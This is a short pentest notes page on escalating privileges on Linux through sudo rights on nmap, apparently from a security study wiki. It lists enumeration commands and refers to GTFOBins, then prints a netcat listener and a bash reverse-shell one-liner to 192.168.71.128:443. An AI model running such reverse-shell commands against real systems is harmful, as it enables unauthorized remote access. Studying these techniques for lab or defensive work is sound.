---
title: "Sudo Nmap Abuse | Linux Privilege Escalation"
description: >-
  Sudo (Nmap) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.
icon: terminal
layout:
  title:
    visible: true
---

# Sudo nmap

## What It Is

Sudoers privilege escalation starts with the commands a user can run through `sudo`. Misconfigured binaries, unsafe script arguments, symlink handling, and vulnerable sudo versions can turn limited sudo rights into a root shell. This specific page focuses on **Sudo (Nmap)** and keeps the exploitation flow practical: identify the condition, validate it safely, then run the smallest payload needed to prove impact.

## Enumeration

Start by confirming the local context and the exact misconfiguration before running the exploit path.

```bash
sudo -l
sudo --version
```

## Examples
Use the following command to check whether our user has sudo privileges:

```bash
sudo -l
```

<div data-full-width="true"><figure><img src="../../.gitbook/assets/Pasted image 20231119224951.png" alt=""><figcaption></figcaption></figure></div>

If you run with **sudo -u jordan nmap** and it is accepted, this means that no password will be requested, and the command is executed as a jordan user:

<figure><img src="../../.gitbook/assets/Pasted image 20231119225125.png" alt=""><figcaption></figcaption></figure>

Search [GTFOBins](https://gtfobins.github.io/) and filter by **Nmap**:

<figure><img src="../../.gitbook/assets/Pasted image 20231119225156.png" alt=""><figcaption></figcaption></figure>

Finally, if we execute the following command, we will get a shell like Jordan

<figure><img src="../../.gitbook/assets/Pasted image 20231119225402.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/Pasted image 20231119225916.png" alt=""><figcaption></figcaption></figure>

Just like with nmap, when you write, it doesn't appear. What we will do is listen to Netcat from our terminal:

```bash
nc -nlvp 443
```

And in the nmap console, run the following command to get an inverted shell:

```bash
bash -c "bash -i >& /dev/tcp/192.168.71.128/443 0>&1"
```

<figure><img src="../../.gitbook/assets/Pasted image 20231119230952.png" alt="" width="563"><figcaption></figcaption></figure>
